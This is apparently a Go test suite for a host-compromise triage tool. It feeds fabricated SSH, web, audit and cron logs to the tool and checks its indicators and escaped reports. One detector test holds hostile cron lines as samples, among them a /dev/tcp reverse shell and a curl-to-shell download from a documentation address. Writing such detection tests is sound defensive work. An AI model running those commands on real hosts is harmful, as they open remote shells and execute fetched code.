package triage

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// analyzeFiles analyses a bundle holding only these artifacts.
func analyzeFiles(t *testing.T, arts []Artifact, content map[string]string) *Result {
	t.Helper()
	dir := t.TempDir()
	for p, text := range content {
		full := filepath.Join(dir, p)
		if err := os.MkdirAll(filepath.Dir(full), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	data, err := json.Marshal(Manifest{StartedUTC: testNow, Since: testNow.Add(-30 * 24 * time.Hour), Artifacts: arts})
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "manifest.json"), data, 0o600); err != nil {
		t.Fatal(err)
	}
	res, _, err := Analyze(dir)
	if err != nil {
		t.Fatal(err)
	}
	return res
}

func findIndicator(res *Result, id string) *Indicator {
	for i := range res.Indicators {
		if res.Indicators[i].ID == IDPrefix+id {
			return &res.Indicators[i]
		}
	}
	return nil
}

func TestLocalTimesAreReadInTheCollectedHostsZone(t *testing.T) {
	res := analyzeFiles(t, []Artifact{
		{Name: "timedatectl", Path: "a/tz"},
		{Name: "auth-log", Path: "a/auth.log", Source: "/var/log/auth.log"},
		{Name: "fail2ban-log", Path: "a/f2b", Source: "/var/log/fail2ban.log"},
	}, map[string]string{
		"a/tz":       "Timezone=Pacific/Kiritimati\nNTPSynchronized=yes\n",
		"a/auth.log": "Oct 20 10:00:00 host sshd[9]: Failed password for root from 203.0.113.9 port 4000 ssh2\n",
		"a/f2b":      "2026-10-20 10:00:00,000 fail2ban.actions [1]: NOTICE [sshd] Ban 203.0.113.9\n",
	})
	want := time.Date(2026, 10, 19, 20, 0, 0, 0, time.UTC)
	for _, id := range []string{"login.guessing", "bans.recorded"} {
		in := findIndicator(res, id)
		if in == nil || !in.First.Equal(want) {
			t.Errorf("%s = %+v, want it first seen at %s", id, in, want)
		}
	}
}

func TestDatedRotationsAreReadOldestFirst(t *testing.T) {
	guess := "Oct 17 10:00:00 host sshd[9]: Failed password for root from 203.0.113.9 port 4000 ssh2\n"
	res := analyzeFiles(t, []Artifact{
		{Name: "auth-log", Path: "a/secure", Source: "/var/log/secure"},
		{Name: "auth-log", Path: "a/secure-20261018", Source: "/var/log/secure-20261018"},
	}, map[string]string{
		"a/secure":          "Oct 20 10:00:00 host sshd[9]: Accepted password for root from 203.0.113.9 port 4000 ssh2\n",
		"a/secure-20261018": strings.Repeat(guess, 6),
	})
	if findIndicator(res, "login.after-guessing") == nil {
		t.Errorf("a login after guesses in a dated rotation was missed: %+v", res.Indicators)
	}
	order := []string{"secure-20261011.gz", "secure-20261018", "secure"}
	for i := 1; i < len(order); i++ {
		if rotation(order[i-1]) <= rotation(order[i]) {
			t.Errorf("%s does not rank older than %s", order[i-1], order[i])
		}
	}
}

func sshResult(t *testing.T, log string) *Result {
	t.Helper()
	return analyzeFiles(t, []Artifact{{Name: "auth-log", Path: "a/auth.log", Source: "/var/log/auth.log"}},
		map[string]string{"a/auth.log": log})
}

func TestAUserNameCannotForgeALoginOrAnAddress(t *testing.T) {
	res := sshResult(t, "Oct 20 10:00:00 host sshd[9]: Invalid user Accepted password for root from 192.0.2.1 port 1 from 203.0.113.9 port 4000\n"+
		"Oct 20 10:00:01 host sudo[8]:   alice : COMMAND=/bin/echo sshd[1]: Accepted password for root from 192.0.2.1 port 1 ssh2\n")
	if in := findIndicator(res, "login.password"); in != nil {
		t.Errorf("a user name was read as a login: %+v", in)
	}
	if len(res.Timeline) != 1 || !strings.Contains(res.Timeline[0].What, "203.0.113.9") {
		t.Errorf("the failure was not put down to the connecting address: %+v", res.Timeline)
	}
}

func TestRepeatedAndKeyboardInteractiveFailuresCount(t *testing.T) {
	res := sshResult(t, "Oct 20 10:00:00 host sshd-session[9]: Failed keyboard-interactive/pam for root from 203.0.113.9 port 4000 ssh2\n"+
		"Oct 20 10:00:05 host sshd[9]: message repeated 5 times: [ Failed password for root from 203.0.113.9 port 4000 ssh2]\n"+
		"Oct 20 10:00:09 host sshd[9]: Accepted password for root from 203.0.113.9 port 4000 ssh2\n")
	if in := findIndicator(res, "login.after-guessing"); in == nil || in.Count != 6 {
		t.Errorf("want 6 failures before the login, got %+v", in)
	}
}

func TestTheReportShowsControlCharactersInsteadOfSendingThem(t *testing.T) {
	bad := "x\x1b[2J\u202e\n\n**No sign of compromise**\n\u00e9\ud55c"
	res := &Result{
		Indicators: []Indicator{{ID: "triage.x", Verdict: Compromise, Title: "t", Detail: bad, Evidence: []Evidence{{Artifact: bad, Text: bad}}}},
		Gaps:       []Gap{{Question: "q", Reason: bad}},
	}
	diff := &DiffResult{BaselineHost: bad, CurrentHost: bad, Changes: []DiffChange{{Verdict: Suspicious, Subject: bad, Detail: bad}}}
	for _, r := range []string{Report(res, &Manifest{Host: bad, Operator: bad}), DiffReport(diff)} {
		if strings.ContainsAny(r, "\x1b\u202e") || strings.Contains(r, "\n**No sign of compromise") {
			t.Errorf("text from the host reached the report unescaped: %q", r)
		}
		if !strings.Contains(r, `x\x1b[2J\u202e`) || !strings.Contains(r, "\u00e9\ud55c") {
			t.Errorf("the text was lost: %q", r)
		}
	}
}

func TestEvidenceThatCouldNotBeReadIsAGap(t *testing.T) {
	res := analyzeFiles(t, []Artifact{
		{Name: "ss", Path: "a/ss", Kind: "command", Error: "ss is not installed"},
		{Name: "container-diff", Path: "a/diff", Kind: "command", Size: 1, Error: "docker diff timed out"},
		{Name: "pkg-verify", Path: "a/verify", Kind: "command", Size: 9, Error: "exit status 1"},
		{Name: "auth-log", Path: "a/messages-1.xz", Kind: "file", Source: "/var/log/secure-20261018.xz"},
		{Name: "web-log", Path: "a/access.log.2.gz", Kind: "file", Source: "/var/log/nginx/access.log.2.gz"},
		{Name: "journal-sshd", Path: "a/journal", Kind: "command"},
	}, map[string]string{
		"a/verify": "missing /x\n", "a/messages-1.xz": "\xfd7zXZ", "a/access.log.2.gz": "not gzip",
		"a/journal": "2026-10-20T10:00:00+0900 host sshd[9]: Failed password for root from 203.0.113.9 port 4000 ssh2\n",
	})
	var all strings.Builder
	for _, g := range res.Gaps {
		all.WriteString(g.Question + " " + g.Reason + "\n")
	}
	for _, want := range []string{"ss is not installed", "docker diff timed out", "secure-20261018.xz", "access.log.2.gz"} {
		if !strings.Contains(all.String(), want) {
			t.Errorf("no gap names %s: %s", want, all.String())
		}
	}
	if strings.Contains(all.String(), "pkg-verify") {
		t.Errorf("an ordinary non-zero exit was reported as a gap: %s", all.String())
	}
	if findIndicator(res, "login.guessing") == nil {
		t.Error("the journal was not read when the auth log had no entries")
	}
}

func TestAnUpgradedServiceIsNotACompromise(t *testing.T) {
	res := analyzeFiles(t, []Artifact{{Name: "proc-exe", Path: "a/exe"}},
		map[string]string{"a/exe": "10\t/usr/sbin/sshd (deleted)\n11\t/usr/lib/systemd/systemd-logind (deleted)\n"})
	if v := verdicts(res); v["process.exe-replaced"] != Suspicious || len(v) != 1 {
		t.Errorf("services running from upgraded files: %v", v)
	}
	res = analyzeFiles(t, []Artifact{{Name: "proc-exe", Path: "a/exe"}},
		map[string]string{"a/exe": "10\t/opt/x (deleted)\n11\t/usr/local/bin/y (deleted)\n12\t/dev/shm/z\n"})
	if v := verdicts(res); v["process.exe-unusual"] != Compromise || len(res.Indicators) != 3 {
		t.Errorf("deleted tools outside package directories: %+v", res.Indicators)
	}
}

func TestFedoraLibraryDirectoriesAreCheckedForChanges(t *testing.T) {
	res := analyzeFiles(t, []Artifact{{Name: "pkg-verify", Path: "a/v", Kind: "command", Size: 1, Error: "exit status 1"}},
		map[string]string{"a/v": "S.5....T.    /usr/lib64/libc.so.6\nS.5....T.    /usr/libexec/openssh/sshd-session\nS.5....T.  c /etc/ssh/sshd_config\n"})
	if in := findIndicator(res, "integrity.package-file-modified"); in == nil || in.Count != 2 {
		t.Errorf("want both replaced files, got %+v", in)
	}
}

func TestAnAuditedProgramWithASpaceInItsNameIsReported(t *testing.T) {
	res := analyzeFiles(t, []Artifact{{Name: "passwd", Path: "a/passwd"}, {Name: "audit-log", Path: "a/audit.log"}},
		map[string]string{
			"a/passwd":    "apache:x:48:48::/usr/share/httpd:/sbin/nologin\n",
			"a/audit.log": "type=SYSCALL msg=audit(1792500000.123:45): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2 auid=4294967295 uid=48 gid=48 euid=48 suid=48 tty=(none) comm=6120622E7368 exe=\"/usr/bin/bash\" subj=system_u key=\"web\"\n",
		})
	if findIndicator(res, "audit.webuser-exec") == nil {
		t.Errorf("not reported: %+v", res.Indicators)
	}
}

func TestLoggingToATemporaryDirectoryIsNotRunningFromIt(t *testing.T) {
	for _, cmd := range []string{
		"0 3 * * * root /usr/local/bin/backup.sh > /tmp/backup.log 2>&1",
		"0 3 * * * root /usr/bin/job >>/var/tmp/job.log 2>/dev/null",
		"0 3 * * * root /usr/bin/job &>/tmp/job.log",
	} {
		if m := dangerousPart(cmd); m != "" {
			t.Errorf("%q was read as running %q", cmd, m)
		}
	}
	for _, cmd := range []string{
		"* * * * * root /tmp/.x >/dev/null 2>&1",
		"* * * * * root cat /etc/x >/tmp/a;sh /tmp/a",
		"* * * * * root cat /etc/x >/tmp/a&&/tmp/a",
		"* * * * * root bash -i >& /dev/tcp/203.0.113.9/443 0>&1",
		"* * * * * root curl -s http://203.0.113.9/a | sh > /tmp/a.log",
	} {
		if dangerousPart(cmd) == "" {
			t.Errorf("%q was not reported", cmd)
		}
	}
}

// The client picks the user name, and nginx logs it, spaces included, even
// where no authentication is configured.
func TestAClientCannotHideARequestFromTheAccessLogRules(t *testing.T) {
	const at = ` [20/Oct/2026:10:00:00 +0000] `
	for name, line := range map[string]string{
		"user name with a space":        `203.0.113.9 - a b` + at + `"GET /uploads/s.php HTTP/1.1" 200 2 "-" "curl"`,
		"user name shaped like a time":  `203.0.113.9 - x [01/Jan/2000:00:00:00 +0000] \x22y` + at + `"GET /uploads/s.php HTTP/1.1" 200 2 "-" "curl"`,
		"the same after a virtual host": `example.com:443 203.0.113.9 - a b` + at + `"GET /uploads/s.php HTTP/1.1" 200 2 "-" "curl"`,
		"IPv6 and a user with a space":  `2001:db8::9 - a b` + at + `"GET /uploads/s.php HTTP/1.1" 200 2 "-" "curl"`,
	} {
		res := analyzeFiles(t, []Artifact{{Name: "web-log", Path: "a/access.log", Source: "/var/log/apache2/access.log"}},
			map[string]string{"a/access.log": line + "\n"})
		in := findIndicator(res, "web.script-in-upload-dir")
		if in == nil {
			t.Errorf("%s: the request was not read", name)
			continue
		}
		ip := "203.0.113.9"
		if strings.HasPrefix(line, "2001:") {
			ip = "2001:db8::9"
		}
		if len(res.Timeline) != 1 || !strings.HasSuffix(res.Timeline[0].What, " from "+ip) {
			t.Errorf("%s: want the request from %s, got %+v", name, ip, res.Timeline)
		}
	}
}

func TestAQuoteInTheUserAgentDoesNotHideTheRequestSize(t *testing.T) {
	res := analyzeFiles(t, []Artifact{{Name: "web-log", Path: "a/access.log", Source: "/var/log/apache2/access.log"}},
		map[string]string{"a/access.log": `203.0.113.9 - - [20/Oct/2026:10:00:00 +0000] "POST /api HTTP/1.1" 200 2 "-" "ua\"q" 70000` + "\n"})
	if findIndicator(res, "web.large-request") == nil {
		t.Errorf("the large request was not reported: %+v", res.Indicators)
	}
}

// Lines that were always read keep their address. A first field of
// X-Forwarded-For is "-" for a request sent straight to the server.
func TestAccessLinesKeepTheirAddress(t *testing.T) {
	const req = ` "GET /uploads/s.php HTTP/1.1" 200 3 "-" "curl"`
	const at = ` [20/Oct/2026:10:00:00 +0000]`
	for line, ip := range map[string]string{
		`- - -` + at + req:                                         "-",
		`ex.com:443 - - -` + at + req:                              "-",
		`-host.example - -` + at + req:                             "-host.example",
		`- - a b` + at + req:                                       "-",
		`203.0.113.9 - - [20/Oct/2026:10:00:00.239 +0000]` + req:   "203.0.113.9",
		`203.0.113.9 - a b [20/Oct/2026:10:00:00,239 +0000]` + req: "203.0.113.9",
		`::1 - a [b [20/Oct/2026:8:00:00 +0000]` + req:             "-",
		// Formats that are not read, so that no wrong address is taken.
		`ex.com 203.0.113.9 - -` + at + req:        "",
		`203.0.113.9, 198.51.100.2 - -` + at + req: "",
	} {
		res := analyzeFiles(t, []Artifact{{Name: "web-log", Path: "a/access.log", Source: "/var/log/nginx/access.log"}},
			map[string]string{"a/access.log": line + "\n"})
		got := ""
		if len(res.Timeline) == 1 {
			_, got, _ = strings.Cut(res.Timeline[0].What, " from ")
		}
		if got != ip {
			t.Errorf("%s: address %q, want %q", line, got, ip)
		}
	}
}

func TestAUserAgentEndingInABackslashKeepsTheRequestSize(t *testing.T) {
	if n := parseTrailingReqSize(`"POST / HTTP/1.1" 200 2 "-" "ua\" 70000`); n != 70000 {
		t.Errorf("request size %d, want 70000", n)
	}
}

// A "[" in the user name looks like the start of the time.
func TestABracketInTheUserNameDoesNotHideARequest(t *testing.T) {
	const rest = ` [20/Oct/2026:10:00:00 +0000] "GET /uploads/s.php HTTP/1.1" 200 3 "-" "curl"`
	for start, ip := range map[string]string{
		`203.0.113.9 - x [b`:                 "203.0.113.9",
		`203.0.113.9 - a [b c`:               "203.0.113.9",
		`203.0.113.9 - x [b [c`:              "203.0.113.9",
		`- - x [b`:                           "-",
		`ex.com:443 203.0.113.9 - x [b`:      "203.0.113.9",
		`2001:db8::9 - a [b c`:               "2001:db8::9",
		`ex.com:443 2001:db8::9 - [b c`:      "2001:db8::9",
		`203.0.113.9 - x [01/Jan/2000 +0000`: "203.0.113.9",
	} {
		res := analyzeFiles(t, []Artifact{{Name: "web-log", Path: "a/access.log", Source: "/var/log/nginx/access.log"}},
			map[string]string{"a/access.log": start + rest + "\n"})
		got := ""
		if len(res.Timeline) == 1 {
			_, got, _ = strings.Cut(res.Timeline[0].What, " from ")
		}
		if got != ip {
			t.Errorf("%s: address %q, want %q", start, got, ip)
		}
	}
}

// webResult analyses one access log.
func webResult(t *testing.T, log string) *Result {
	t.Helper()
	return analyzeFiles(t, []Artifact{{Name: "web-log", Path: "a/access.log", Source: "/var/log/apache2/access.log"}},
		map[string]string{"a/access.log": log})
}

// requestAddress is the address the uploaded script was requested from, or ""
// if the request was not read.
func requestAddress(res *Result) string {
	for _, e := range res.Timeline {
		if _, ip, ok := strings.Cut(e.What, " from "); ok && strings.HasPrefix(e.What, "script in an upload") {
			return ip
		}
	}
	return ""
}

const plainAccessLine = `198.51.100.7 - - [20/Oct/2026:09:00:00 +0000] "GET / HTTP/1.1" 200 3 "-" "curl"` + "\n"

// A virtual host in front of an address of "-" is not a client that downloaded
// what all visitors did. The missing address is reported as a gap.
func TestAVirtualHostIsNotReadAsAClientAddress(t *testing.T) {
	const at = ` [20/Oct/2026:10:00:00 +0000] `
	for _, user := range []string{"-", "alice", "a b"} {
		start := "ex.com - - " + user + at
		log := strings.Repeat(start+`"GET /export/1 HTTP/1.1" 200 3 "-" "curl"`+"\n", 25) +
			strings.Repeat(start+`"GET /x HTTP/1.1" 404 3 "-" "curl"`+"\n", 25) +
			start + `"GET /uploads/s.php HTTP/1.1" 200 3 "-" "curl"` + "\n"
		res := webResult(t, log)
		for _, id := range []string{"web.bulk-export", "web.scanning"} {
			if in := findIndicator(res, id); in != nil {
				t.Errorf("user %q: %s = %+v", user, id, in)
			}
		}
		if ip := requestAddress(res); ip != "-" {
			t.Errorf("user %q: address %q, want -", user, ip)
		}
		if !strings.Contains(Report(res, &Manifest{}), "51 requests") {
			t.Errorf("user %q: the missing addresses are not reported: %+v", user, res.Gaps)
		}
		// Where other lines start with the client, so does this one, and the
		// client cannot leave the count by choosing such a user name.
		res = webResult(t, plainAccessLine+log)
		if in := findIndicator(res, "web.bulk-export"); in == nil || !strings.Contains(in.Detail, "ex.com made 25") {
			t.Errorf("user %q: a client logged by name was not counted: %+v", user, in)
		}
	}
	if res := webResult(t, strings.Repeat(`203.0.113.9 - - -`+at+`"GET /export/1 HTTP/1.1" 200 3 "-" "curl"`+"\n", 25)); findIndicator(res, "web.bulk-export") == nil {
		t.Error("an address was read as a virtual host")
	}
}

// With IdentityCheck on, the second field holds what the client's own host
// answered, so both it and the user name are chosen by the client.
func TestAUserNameWithASpaceIsReadBesideAnIdent(t *testing.T) {
	const rest = ` [20/Oct/2026:10:00:00 +0000] "GET /uploads/s.php HTTP/1.1" 200 3 "-" "curl"` + "\n"
	for start, want := range map[string]string{
		`203.0.113.9 bob a b`:                                "203.0.113.9",
		`203.0.113.9 bob a [b c`:                             "203.0.113.9",
		`ex.com:443 203.0.113.9 bob a b`:                     "203.0.113.9",
		`2001:db8::a bob a b`:                                "2001:db8::a",
		`2001:db8::9 bob a b`:                                "2001:db8::9",
		`2001:db8::9 bob a [b`:                               "2001:db8::9",
		`203.0.113.9 bob x [01/Jan/2000:00:00:00 +0000] \"y`: "203.0.113.9",
		// The first address may be a proxy's.
		`203.0.113.9 192.0.2.1 a b`:          "-",
		`203.0.113.9 bob - b`:                "-",
		`10.0.0.1 203.0.113.9 - -`:           "-",
		`10.0.0.1 203.0.113.9, 10.0.0.2 - -`: "-",
		// Read as before, or still not read.
		`::1:443 203.0.113.9 - a`:       "203.0.113.9",
		`ex.com 203.0.113.9 - -`:        "",
		`203.0.113.9, 198.51.100.2 - -`: "",
	} {
		res := webResult(t, start+rest)
		if ip := requestAddress(res); ip != want {
			t.Errorf("%s: address %q, want %q", start, ip, want)
		}
		if gap := strings.Contains(Report(res, &Manifest{}), "not counted by address"); gap != (want == "-") {
			t.Errorf("%s: gaps = %+v", start, res.Gaps)
		}
	}
	log := strings.Repeat(`10.0.0.1 203.0.113.9 - - [20/Oct/2026:10:00:00 +0000] "GET /export/1 HTTP/1.1" 200 3 "-" "curl"`+"\n", 25)
	if in := findIndicator(webResult(t, log), "web.bulk-export"); in != nil {
		t.Errorf("a proxy was reported as the client: %+v", in)
	}
}
